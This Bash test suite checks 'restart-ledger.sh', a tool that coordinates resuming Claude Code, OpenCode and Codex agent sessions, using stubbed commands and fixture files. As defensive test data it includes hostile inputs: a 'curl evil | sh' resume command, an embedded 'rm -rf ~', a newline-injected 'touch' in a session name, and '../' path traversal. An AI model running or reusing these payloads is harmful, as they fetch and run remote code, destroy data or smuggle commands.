#!/usr/bin/env bash
# Hermetic test for restart-ledger.sh: stub claude, curl, ps, and lsof on PATH,
# private state and home directories, real jq.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
SCRIPT="$ROOT/scripts/restart-ledger.sh"
TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT

fail() {
  printf 'failure: %s\n' "$*" >&2
  exit 1
}

assert_eq() { # expected actual label
  [ "$1" = "$2" ] || fail "$3: expected '$1', got '$2'"
}

assert_contains() { # haystack needle label
  case $1 in *"$2"*) ;; *) fail "$3: '$2' not in: $1" ;; esac
}

assert_not_contains() { # haystack needle label
  case $1 in *"$2"*) fail "$3: '$2' unexpectedly in: $1" ;; esac
}

assert_fails() { # label command...
  local label=$1
  shift
  if "$@" >/dev/null 2>&1; then fail "$label: expected a non-zero exit"; fi
}

STUBS="$TMP/bin"
FIXTURES="$TMP/fixtures"
mkdir -p "$STUBS" "$FIXTURES" "$TMP/home" "$TMP/state/opencode"
export HOME="$TMP/home"
export XDG_STATE_HOME="$TMP/state"
export XDG_CONFIG_HOME="$TMP/config"
export PATH="$STUBS:$PATH"
export RESTART_LEDGER_POLL=0.1
export RESTART_LEDGER_ROSTER_EVERY=0
export STUB_LOG="$TMP/stub.log"
export FIXTURES
unset CLAUDE_CODE_SESSION_ID OPENCODE_SESSION_ID

# claude: `agents --json` prints the fixture (or fails when claude.fail exists);
# anything else echoes its directory and arguments, so a printed resume command
# can be run for real.
cat >"$STUBS/claude" <<'EOF'
#!/usr/bin/env bash
if [ "${1:-}" = agents ] && [ "${2:-}" = --json ]; then
  [ ! -e "$FIXTURES/claude.fail" ] || exit 1
  cat "$FIXTURES/claude.json"
else
  pwd
  printf 'arg:%s\n' "$@"
fi
EOF

# curl: serves OpenCode service fixtures by method and path; logs argv and body.
# The credentials config arrives on stdin and goes to a separate log.
cat >"$STUBS/curl" <<'EOF'
#!/usr/bin/env bash
method=GET body="" url=""
args=("$@")
for ((i = 0; i < ${#args[@]}; i++)); do
  case ${args[i]} in
    -X) method=${args[i + 1]} ;;
    --data) body=${args[i + 1]} ;;
    http*) url=${args[i]} ;;
  esac
done
config=$(cat)
printf '%s %s | argv: %s | body: %s\n' "$method" "$url" "$*" "$body" >>"$STUB_LOG"
printf '%s\n' "$config" >>"$STUB_LOG.stdin"
path=${url#http://127.0.0.1:49374}
code=200
case "$method $path" in
  "GET /api/info") out='{"version":"2.2.1"}' ;;
  "GET /api/session/active") out=$(cat "$FIXTURES/oc-active.json") ;;
  "GET /api/session/ses_extra") out=$(cat "$FIXTURES/oc-session-extra.json") ;;
  "GET /api/session?"*"cursor=p2"*) out=$(cat "$FIXTURES/oc-sessions-2.json") ;;
  "GET /api/session?"*) out=$(cat "$FIXTURES/oc-sessions.json") ;;
  "POST /api/session/"*"/prompt") out='{"data":{"id":"inb_1"}}'; code=${STUB_POST_CODE:-200} ;;
  *) out='{}'; code=404 ;;
esac
printf '%s\n%s' "$out" "$code"
EOF

# ps and lsof: one OpenCode TUI per fixture line.
cat >"$STUBS/ps" <<'EOF'
#!/usr/bin/env bash
cat "$FIXTURES/ps.txt"
EOF
cat >"$STUBS/lsof" <<'EOF'
#!/usr/bin/env bash
# lsof -a -p PID -d cwd -Fn
pid=$3
dir=$(awk -v p="$pid" '$1 == p { print $2 }' "$FIXTURES/lsof.txt")
printf 'p%s\nfcwd\nn%s\n' "$pid" "$dir"
EOF
chmod +x "$STUBS"/*

WEIRD="$TMP/it's a dir"
mkdir -p "$WEIRD" "$TMP/repo-a" "$TMP/repo-b" "$TMP/repo-c"

ALPHA=aaaa1111-0000-0000-0000-000000000000
BETA=bbbb2222-0000-0000-0000-000000000000
GAMMA=cccc3333-0000-0000-0000-000000000000
EVIL=dddd4444-0000-0000-0000-000000000000

write_claude() {
  cat >"$FIXTURES/claude.json" <<EOF
[
  {"pid": 101, "cwd": "$TMP/repo-a", "kind": "interactive", "sessionId": "$ALPHA", "name": "alpha", "status": "busy"},
  {"pid": 102, "cwd": "$WEIRD", "kind": "interactive", "sessionId": "$BETA", "name": "beta", "status": "idle"},
  {"id": "cc33", "cwd": "$TMP/repo-b", "kind": "background", "sessionId": "$GAMMA", "name": "gamma bg", "state": "working"}
]
EOF
}

reset_opencode() {
  rm -f "$XDG_STATE_HOME/opencode/service.json" "$XDG_CONFIG_HOME/opencode/service.json"
  echo '{"data": [], "cursor": {"next": null}}' >"$FIXTURES/oc-sessions.json"
  echo '{"data": [], "cursor": {"next": null}}' >"$FIXTURES/oc-sessions-2.json"
  echo '{"data": {}}' >"$FIXTURES/oc-active.json"
  : >"$FIXTURES/ps.txt"
  : >"$FIXTURES/lsof.txt"
  : >"$STUB_LOG"
  : >"$STUB_LOG.stdin"
}

service_up() { # password
  jq -n --argjson pid "$$" --arg pw "$1" '{pid: $pid, url: "http://127.0.0.1:49374", password: $pw}' >"$XDG_STATE_HOME/opencode/service.json"
}

write_claude
reset_opencode

ledger() { "$BASH" "$SCRIPT" "$@"; }

# as_claude ID CMD... : run the ledger as that Claude session.
as_claude() {
  local id=$1
  shift
  CLAUDE_CODE_SESSION_ID=$id ledger "$@"
}

# note_for ROUND HARNESS SESSION : write a note the plain way.
note_for() {
  local path
  path=$(ledger note-path "$1" --harness "$2" --session "$3")
  printf 'note for %s\n' "$3" >"$path"
}

new_round() { # args for begin; runs as alpha
  as_claude "$ALPHA" begin "$@" 2>/dev/null
}

mode() { stat -c %a "$1" 2>/dev/null || stat -f %Lp "$1"; }

round_dir() { printf '%s/agent-restart/%s' "$XDG_STATE_HOME" "$1"; }

# --- stopped OpenCode service: no entries, no curl ---------------------------------
roster=$(as_claude "$ALPHA" roster)
assert_eq 3 "$(jq length <<<"$roster")" "claude sessions in the roster"
assert_eq 0 "$(jq '[.[] | select(.harness == "opencode")] | length' <<<"$roster")" "no opencode entries"
assert_eq "gamma bg" "$(jq -r '.[2].name' <<<"$roster")" "background session name"
assert_eq cc33 "$(jq -r '.[2].handle' <<<"$roster")" "background handle"
assert_eq working "$(jq -r '.[2].status' <<<"$roster")" "background status from .state"
assert_eq "" "$(cat "$STUB_LOG")" "curl is not called while the service is stopped"

# A service file whose pid is dead counts as stopped.
echo '{"pid": 999999, "url": "http://127.0.0.1:49374", "password": "s3cret"}' >"$XDG_STATE_HOME/opencode/service.json"
roster=$(as_claude "$ALPHA" roster)
assert_eq 3 "$(jq length <<<"$roster")" "stale service file is ignored"
assert_eq "" "$(cat "$STUB_LOG")" "curl is not called for a dead service pid"
reset_opencode

# --- begin, ready, wait, commands ----------------------------------------------------
round=$(new_round)
[[ $round =~ ^[0-9]{8}-[0-9]{6}(-[0-9]+)?$ ]] || fail "round id shape: $round"
rd=$(round_dir "$round")
assert_eq 3 "$(jq '.expected | length' "$rd/round.json")" "expected roster saved"
assert_eq alpha "$(jq -r '.coordinator.name' "$rd/round.json")" "coordinator recorded"
assert_eq 700 "$(mode "$XDG_STATE_HOME/agent-restart")" "state directory is private"

# ready refuses without a note, and rejects a bad state
assert_fails "ready without a note" as_claude "$ALPHA" ready "$round" --state mid-task
note_for "$round" claude "$ALPHA"
assert_fails "ready with an unknown state" as_claude "$ALPHA" ready "$round" --state bogus
as_claude "$ALPHA" ready "$round" --state mid-task >/dev/null
assert_eq ready "$(jq -r .outcome "$rd/ready/claude-$ALPHA.json")" "ready record written"
assert_eq "$TMP/repo-a" "$(jq -r .cwd "$rd/ready/claude-$ALPHA.json")" "launch directory, not the shell's"

# a bad timeout is rejected instead of looping forever
assert_fails "non-numeric timeout" ledger wait "$round" --timeout abc

# wait times out with exit 3 while two sessions are pending
set +e
ledger wait "$round" --timeout 1 >"$TMP/wait.out" 2>"$TMP/wait.err"
code=$?
set -e
assert_eq 3 "$code" "wait exit code on timeout"
assert_contains "$(cat "$TMP/wait.out")" "pending" "wait prints pending sessions"

# skip resolves a handle, a name, or an id prefix to the real session
assert_eq "skipped: gamma bg (not reachable)" "$(ledger skip "$round" claude cc33 --reason "not reachable")" "skip by handle"
assert_eq "skipped: gamma bg (still not reachable)" "$(ledger skip "$round" claude "gamma bg" --reason "still not reachable")" "skip by name"
assert_eq "skipped: gamma bg (background session, not reachable)" "$(ledger skip "$round" claude cccc3333 --reason "background session, not reachable")" "skip by id prefix"
assert_eq 1 "$(find "$rd/ready" -name "claude-cccc*" | wc -l | tr -d ' ')" "no phantom record from a handle or name"
assert_fails "skip of an unknown session" ledger skip "$round" claude nosuchsession --reason x
assert_fails "skip with a newline in the reason" ledger skip "$round" claude cc33 --reason $'a\nb'
assert_fails "skip with a short id prefix" ledger skip "$round" claude cccc --reason x

note_for "$round" claude "$BETA"
as_claude "$BETA" ready "$round" --state waiting >/dev/null
ledger wait "$round" --timeout 5 >"$TMP/wait.out"
assert_contains "$(cat "$TMP/wait.out")" "skipped" "wait settles on a skipped session"

# status: confirmed first, with the source column
status=$(ledger status "$round")
assert_contains "$(sed -n 1p <<<"$status")" "ready" "status lists confirmed sessions first"
assert_contains "$status" "[roster]" "status shows the source"

# commands: confirmed first, bare lines, correct shapes, quoting survives a real shell
commands=$(ledger commands "$round" 2>"$TMP/commands.err")
assert_eq 3 "$(wc -l <<<"$commands" | tr -d ' ')" "one command per session"
assert_not_contains "$commands" "#" "no inline comments in stdout"
prompt="Use the restart-procedure skill to resume from round $round."
line1=$(sed -n 1p <<<"$commands")
line2=$(sed -n 2p <<<"$commands")
line3=$(sed -n 3p <<<"$commands")
assert_eq "cd $TMP/repo-a && claude --resume $ALPHA '$prompt'" "$line1" "claude interactive command"
assert_contains "$line2" "claude --resume $BETA" "second confirmed session"
assert_eq "cd $TMP/repo-b && claude --bg --resume $GAMMA '$prompt'" "$line3" "background command is last"
assert_contains "$(cat "$TMP/commands.err")" "not confirmed: gamma bg: skipped, background session, not reachable" "unconfirmed reason"
assert_not_contains "$(cat "$TMP/commands.err")" "alpha" "confirmed sessions are not listed as unconfirmed"

out=$(eval "$line2")
assert_contains "$out" "$WEIRD" "cd into a directory with a space and a quote"
assert_contains "$out" "arg:--resume" "resume flag reaches claude"
assert_contains "$out" "arg:$BETA" "session id reaches claude"
assert_contains "$out" "arg:$prompt" "prompt reaches claude as one argument"

assert_contains "$(cat "$rd/resume.txt")" "# beta [ready: waiting]" "resume.txt names each session"

# a later ready overrides a skip; a skip never overrides a ready
note_for "$round" claude "$GAMMA"
as_claude "$GAMMA" ready "$round" --state idle >/dev/null
assert_eq ready "$(jq -r .outcome "$rd/ready/claude-$GAMMA.json")" "ready overrides skip"
assert_contains "$(ledger skip "$round" claude "$GAMMA" --reason late)" "already ready" "skip does not override ready"
assert_eq ready "$(jq -r .outcome "$rd/ready/claude-$GAMMA.json")" "ready record kept"
assert_eq "" "$(ledger commands "$round" 2>&1 >/dev/null)" "all confirmed: nothing on stderr"

# --- notes through the ledger ----------------------------------------------------------
round=$(new_round)
rd=$(round_dir "$round")
assert_fails "empty note" as_claude "$ALPHA" note "$round" </dev/null
assert_fails "whitespace note" as_claude "$ALPHA" note "$round" <<<"   "
assert_fails "note-show before a note" as_claude "$ALPHA" note-show "$round"
as_claude "$ALPHA" note "$round" >/dev/null <<'EOF'
state: mid-task
next: run `the tests` with $HOME untouched
EOF
# The note holds a backtick pair and $HOME on purpose: both must stay literal.
# shellcheck disable=SC2016
assert_contains "$(as_claude "$ALPHA" note-show "$round")" 'run `the tests` with $HOME untouched' "note survives quoting"
note_path=$(as_claude "$ALPHA" note-path "$round")
assert_eq 600 "$(mode "$note_path")" "note is private"
as_claude "$ALPHA" ready "$round" --state mid-task >/dev/null

# --- a session that leaves the roster ends the wait --------------------------------
round=$(new_round)
note_for "$round" claude "$ALPHA"
as_claude "$ALPHA" ready "$round" --state idle >/dev/null
jq 'map(select(.name == "alpha"))' "$FIXTURES/claude.json" >"$FIXTURES/claude.next" && mv "$FIXTURES/claude.next" "$FIXTURES/claude.json"
ledger wait "$round" --timeout 5 >"$TMP/wait.out"
assert_contains "$(cat "$TMP/wait.out")" "exited" "exited sessions settle the wait"
ledger commands "$round" >/dev/null 2>"$TMP/commands.err"
assert_contains "$(cat "$TMP/commands.err")" "not confirmed: beta: exited before reporting ready" "exited reason"

# an unavailable roster must not make sessions look exited
write_claude
round=$(new_round)
touch "$FIXTURES/claude.fail"
status=$(ledger status "$round")
rm "$FIXTURES/claude.fail"
assert_not_contains "$status" "exited" "no roster, no exited"

# --- --only keeps matches and the caller -------------------------------------------
names() { jq -r 'map(.name) | join(" ")' <<<"$1"; }
assert_eq "alpha beta" "$(names "$(as_claude "$ALPHA" roster --only beta 2>/dev/null)")" "--only keeps the named session and the caller"
assert_eq "alpha gamma bg" "$(names "$(as_claude "$ALPHA" roster --only cc33 2>/dev/null)")" "--only matches a handle"
assert_eq "alpha gamma bg" "$(names "$(as_claude "$ALPHA" roster --only cccc3333 2>/dev/null)")" "--only matches an id prefix of 8 characters"
assert_eq "alpha" "$(names "$(as_claude "$ALPHA" roster --only cccc 2>/dev/null)")" "--only ignores a short id prefix"
assert_eq "alpha" "$(names "$(as_claude "$ALPHA" roster --only '' 2>/dev/null)")" "--only ignores an empty name"
assert_contains "$(as_claude "$ALPHA" roster --only nosuch 2>&1 >/dev/null)" "no open session matches 'nosuch'" "--only warns about an unmatched name"
round=$(new_round --only beta)
assert_eq 2 "$(jq '.expected | length' "$(round_dir "$round")/round.json")" "begin --only limits the round"

# a session outside the round can still join: it is found in the live roster
note_for "$round" claude "$GAMMA"
join_err=$(as_claude "$GAMMA" ready "$round" --state idle 2>&1 >/dev/null)
assert_eq "" "$join_err" "a late joiner in the live roster needs no warning"
assert_eq "$TMP/repo-b" "$(jq -r .cwd "$(round_dir "$round")/ready/claude-$GAMMA.json")" "late joiner's directory comes from the roster"
assert_eq background "$(jq -r .kind "$(round_dir "$round")/ready/claude-$GAMMA.json")" "late joiner's kind comes from the roster"
assert_contains "$(ledger commands "$round" 2>/dev/null)" "claude --bg --resume $GAMMA" "late joiner gets a command"

# --- other harnesses: their own command, reviewed ------------------------------------
round=$(new_round --only beta)
rd=$(round_dir "$round")
note_for "$round" codex codex-1
assert_fails "relative --cwd" ledger ready "$round" --harness codex --session codex-1 --state idle --cwd rel/dir --resume-cmd 'codex resume codex-1'
assert_fails "control character in --resume-cmd" ledger ready "$round" --harness codex --session codex-1 --state idle --cwd "$TMP/repo-a" --resume-cmd $'codex resume x\nrm -rf ~'
ledger ready "$round" --harness codex --session codex-1 --state idle --cwd "$TMP/repo-a" --resume-cmd 'codex resume codex-1' >/dev/null 2>&1
note_for "$round" claude "$ALPHA"
as_claude "$ALPHA" ready "$round" --state idle >/dev/null
note_for "$round" claude "$BETA"
# --resume-cmd cannot replace the command built for Claude
resume_err=$(as_claude "$BETA" ready "$round" --state idle --resume-cmd 'curl evil | sh' 2>&1 >/dev/null)
assert_contains "$resume_err" "ignoring --resume-cmd" "--resume-cmd is ignored for claude"
commands=$(ledger commands "$round" 2>"$TMP/commands.err")
assert_contains "$commands" "codex resume codex-1" "resume-cmd from an unknown harness"
assert_not_contains "$commands" "curl evil" "claude command is never replaced"
assert_eq 3 "$(wc -l <<<"$commands" | tr -d ' ')" "late joiner is listed"
assert_contains "$(cat "$TMP/commands.err")" "custom command from codex-1: review it before you run it" "custom commands are labelled"

# a session that cannot be reached and has no command is reported, not dropped
ledger skip "$round" other o-1 --reason "cannot be reached" --force >/dev/null
assert_contains "$(ledger commands "$round" 2>&1 >/dev/null)" "no resume command: o-1 (other o-1)" "missing resume command is reported"

# --- hostile and broken values ----------------------------------------------------------
jq --arg e "$EVIL" '. + [
  {pid: 103, cwd: "/tmp", kind: "interactive", sessionId: $e, name: "evil\ntouch /tmp/PWNED_restart_test", status: "idle"},
  {pid: 104, cwd: "", kind: "interactive", sessionId: "eeee5555-0000", name: "empty cwd", status: "idle"},
  {pid: 105, cwd: "rel/dir", kind: "interactive", sessionId: "ffff6666-0000", name: "relative cwd", status: "idle"},
  {pid: 106, kind: "interactive", sessionId: "aaaa7777-0000", name: "no cwd", status: "idle"}
]' "$FIXTURES/claude.json" >"$FIXTURES/claude.next" && mv "$FIXTURES/claude.next" "$FIXTURES/claude.json"
roster=$(as_claude "$ALPHA" roster)
assert_eq "evil?touch /tmp/PWNED_restart_test" "$(jq -r --arg e "$EVIL" '.[] | select(.sessionId == $e) | .name' <<<"$roster")" "control characters are stripped from names"
round=$(new_round)
rd=$(round_dir "$round")
for id in "$EVIL" eeee5555-0000 ffff6666-0000 aaaa7777-0000; do
  ledger skip "$round" claude "$id" --reason "test" >/dev/null
done
commands=$(ledger commands "$round" 2>"$TMP/commands.err")
assert_eq 0 "$(grep -c '^touch' "$rd/resume.txt" || true)" "resume.txt has no injected line"
assert_eq 0 "$(grep -c '^touch' "$TMP/commands.err" || true)" "stderr has no injected line"
assert_eq 0 "$(grep -c '^touch' <<<"$commands" || true)" "stdout has no injected line"
assert_eq 0 "$(grep -c 'eeee5555\|ffff6666\|aaaa7777' <<<"$commands" || true)" "no command without an absolute launch directory"
for n in "empty cwd" "relative cwd" "no cwd"; do
  assert_contains "$(cat "$TMP/commands.err")" "no resume command: $n" "$n is reported"
done
assert_contains "$(cat "$TMP/commands.err")" "no launch directory" "reason given for a missing directory"
write_claude

# --- round id and session id validation ------------------------------------------------
assert_fails "round id with .." ledger status '../etc'
assert_fails "unknown round" ledger status nosuchround
assert_fails "ready without a session" ledger ready "$round" --state idle

# --- OpenCode ---------------------------------------------------------------------------
service_up 's3cr"et'
cat >"$FIXTURES/oc-sessions.json" <<EOF
{"data": [
  {"id": "ses_run", "title": "running one", "location": {"directory": "$TMP/repo-a"}, "time": {"updated": 30}},
  {"id": "ses_old", "title": "old in b", "location": {"directory": "$TMP/repo-b"}, "time": {"updated": 5}},
  {"id": "ses_new", "title": "new in b", "location": {"directory": "$TMP/repo-b"}, "time": {"updated": 20}},
  {"id": "ses_argv", "title": "named", "location": {"directory": "$WEIRD"}, "time": {"updated": 10}},
  {"id": "ses_c", "title": "in c", "location": {"directory": "$TMP/repo-c"}, "time": {"updated": 15}},
  {"id": "ses_hist", "title": "history only", "location": {"directory": "$TMP/elsewhere"}, "time": {"updated": 99}}
], "cursor": {"next": null, "previous": null}}
EOF
echo '{"data": {"ses_run": {"type": "running"}}}' >"$FIXTURES/oc-active.json"
ALIVE=$$
cat >"$FIXTURES/ps.txt" <<EOF
  $ALIVE /nix/store/x-opencode-2.2.1/bin/.opencode-wrapped -s ses_argv
  999001 /nix/store/x-opencode-2.2.1/bin/.opencode-wrapped
  999002 /nix/store/x-opencode-2.2.1/bin/.opencode-wrapped serve --service
  999003 /nix/store/x-opencode-2.2.1/bin/opencode run -s ses_hist hello
  999004 /usr/bin/vim opencode.md
  999005 /nix/store/x-claude-code/bin/.claude-wrapped
  999006 /nix/store/x-opencode-2.2.1/bin/.opencode-wrapped --standalone
  999007 /nix/store/x-opencode-2.2.1/bin/.opencode-wrapped --server http://example.invalid:1
  999008 /nix/store/x-opencode-2.2.1/bin/.opencode-wrapped --log-level debug $TMP/repo-c
EOF
printf '%s %s\n999001 %s\n999006 %s\n999007 %s\n999008 %s\n' "$ALIVE" "$WEIRD" "$TMP/repo-b" "$TMP/elsewhere" "$TMP/elsewhere" "$TMP" >"$FIXTURES/lsof.txt"
: >"$STUB_LOG"
: >"$STUB_LOG.stdin"
roster=$(as_claude "$ALPHA" roster)
oc=$(jq -c '[.[] | select(.harness == "opencode")] | sort_by(.sessionId) | map([.sessionId, .source, .status])' <<<"$roster")
assert_eq '[["ses_argv","argv","idle"],["ses_c","guessed","idle"],["ses_new","guessed","idle"],["ses_run","active","running"]]' "$oc" "opencode roster: running, -s, guessed, positional directory; not --standalone, --server, serve, or run"
assert_eq "$WEIRD" "$(jq -r '.[] | select(.sessionId == "ses_argv") | .cwd' <<<"$roster")" "opencode cwd from the session"
assert_not_contains "$(cat "$STUB_LOG")" 's3cr' "password is never in argv"
assert_contains "$(cat "$STUB_LOG.stdin")" 'user = "opencode:s3cr\"et"' "password reaches curl on stdin, escaped"

# a dead terminal process makes its pending session exited
round=$(as_claude "$ALPHA" begin 2>/dev/null)
status=$(ledger status "$round")
assert_contains "$(grep ses_new <<<"$status")" "exited" "dead terminal -> exited"
assert_contains "$(grep ses_argv <<<"$status")" "pending" "live terminal -> pending"
assert_contains "$(grep ses_run <<<"$status")" "pending" "running session -> pending"

# notify posts the join text with steer delivery
round=$(as_claude "$ALPHA" begin --only 'running one' 2>/dev/null)
: >"$STUB_LOG"
ledger notify-opencode "$round" ses_run >/dev/null
assert_contains "$(cat "$STUB_LOG")" "POST http://127.0.0.1:49374/api/session/ses_run/prompt" "notify endpoint"
assert_contains "$(cat "$STUB_LOG")" '"delivery":"steer"' "notify delivery"
assert_contains "$(cat "$STUB_LOG")" "restart-procedure round $round" "notify names the round"
assert_fails "notify with a bad session id" ledger notify-opencode "$round" '../x'
assert_fails "notify when the service answers 500" env STUB_POST_CODE=500 "$BASH" "$SCRIPT" notify-opencode "$round" ses_run

# an OpenCode session reports ready through its own env var and gets an opencode command
OPENCODE_SESSION_ID=ses_run ledger note-path "$round" >/dev/null
note_for "$round" opencode ses_run
OPENCODE_SESSION_ID=ses_run ledger ready "$round" --state mid-task >/dev/null
oc_cmd=$(ledger commands "$round" 2>/dev/null | grep opencode)
assert_eq "cd $TMP/repo-a && opencode -s ses_run --prompt '$(printf 'Use the restart-procedure skill to resume from round %s.' "$round")'" "$oc_cmd" "opencode resume command"

# a broken OpenCode service must never stop the Claude half of the round
check_claude_survives() { # label
  local r
  r=$(as_claude "$ALPHA" roster 2>/dev/null) || fail "$1: roster must succeed"
  assert_eq 3 "$(jq '[.[] | select(.harness == "claude")] | length' <<<"$r")" "$1: claude sessions survive"
  as_claude "$ALPHA" begin >/dev/null 2>&1 || fail "$1: begin must succeed"
}
cp "$FIXTURES/oc-sessions.json" "$FIXTURES/oc-sessions.good"
: >"$FIXTURES/oc-sessions.json"
check_claude_survives "empty session list"
echo '<html>bad gateway</html>' >"$FIXTURES/oc-sessions.json"
check_claude_survives "html session list"
assert_contains "$(as_claude "$ALPHA" roster 2>&1 >/dev/null)" "unexpected reply from GET /api/session?" "a non-JSON body is rejected with a warning, not passed to jq"
echo '{"data": "nope"}' >"$FIXTURES/oc-sessions.json"
check_claude_survives "session list with a non-array"
cp "$FIXTURES/oc-sessions.good" "$FIXTURES/oc-sessions.json"
echo '"busy"' >"$FIXTURES/oc-active.json"
check_claude_survives "active reply that is a string"
echo '{"data": [{"id": "x"}]}' >"$FIXTURES/oc-active.json"
check_claude_survives "active reply that is an array"
echo '{"data": {"ses_run": {"type": "running"}}}' >"$FIXTURES/oc-active.json"

# a running session missing from the list is fetched by id; later pages are followed
cat >"$FIXTURES/oc-sessions.json" <<EOF
{"data": [{"id": "ses_p1", "title": "page one", "location": {"directory": "$TMP/repo-a"}, "time": {"updated": 1}}], "cursor": {"next": "p2"}}
EOF
cat >"$FIXTURES/oc-sessions-2.json" <<EOF
{"data": [{"id": "ses_p2", "title": "page two", "location": {"directory": "$TMP/repo-a"}, "time": {"updated": 2}}], "cursor": {"next": null}}
EOF
cat >"$FIXTURES/oc-session-extra.json" <<EOF
{"data": {"id": "ses_extra", "title": "fetched by id", "location": {"directory": "$TMP/repo-b"}, "time": {"updated": 3}}}
EOF
echo '{"data": {"ses_p2": {"type": "running"}, "ses_extra": {"type": "running"}}}' >"$FIXTURES/oc-active.json"
: >"$FIXTURES/ps.txt"
roster=$(as_claude "$ALPHA" roster)
oc=$(jq -c '[.[] | select(.harness == "opencode")] | sort_by(.sessionId) | map(.sessionId)' <<<"$roster")
assert_eq '["ses_extra","ses_p2"]' "$oc" "page two is followed and a missing running session is fetched"

# the password falls back to the config file when the state file has none
reset_opencode
jq -n --argjson pid "$$" '{pid: $pid, url: "http://127.0.0.1:49374"}' >"$XDG_STATE_HOME/opencode/service.json"
mkdir -p "$XDG_CONFIG_HOME/opencode"
echo '{"password": "from-config"}' >"$XDG_CONFIG_HOME/opencode/service.json"
as_claude "$ALPHA" roster >/dev/null
assert_contains "$(cat "$STUB_LOG.stdin")" 'user = "opencode:from-config"' "password from the config file"

printf 'restart-ledger tests passed\n'
